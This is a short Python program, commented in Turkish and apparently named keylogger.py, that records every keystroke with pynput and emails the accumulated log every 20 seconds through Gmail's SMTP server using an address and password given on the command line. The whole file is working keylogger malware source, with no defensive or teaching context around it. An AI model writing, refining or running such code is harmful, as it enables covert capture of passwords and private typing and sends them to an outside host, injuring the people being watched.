import pynput.keyboard as keyboard
import smtplib
import optparse
import threading

log = ""
email = ""
password = ""

# --- Callback (klavye kaydı) ---
def callback_function(key):
    global log

    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        else:
            log += f" [{str(key)}] "

    print(log)


# --- E-mail gönderme function ---
def send_email(email, password, message):
    try:
        smtp = smtplib.SMTP("smtp.gmail.com", 587)
        smtp.starttls()
        smtp.login(email, password)
        smtp.sendmail(email, email, message)
        smtp.quit()
    except Exception as e:
        print("[!] Email gönderilemedi:", e)


# --- Periyodik gönderim ---
def thread_function():
    global log
    if log.strip() != "":
        send_email(email, password, log.encode("utf-8"))
        log = ""  # gönderim sonrası sıfırla

    timer = threading.Timer(20, thread_function)
    timer.daemon = True
    timer.start()


# --- Argümanlar ---
option_parser = optparse.OptionParser()
option_parser.add_option("-e", "--email", dest="email", help="Email address")
option_parser.add_option("-p", "--password", dest="password", help="Password")
(options, _) = option_parser.parse_args()

email = options.email
password = options.password

if not email or not password:
    print("Kullanım: python keylogger.py -e <email> -p <password>")
    exit()


# --- Listener başlat ---
def main():
    print("[*] Listener başlatıldı...")
    thread_function()

    with keyboard.Listener(on_press=callback_function) as listener:
        listener.join()


if __name__ == "__main__":
    main()
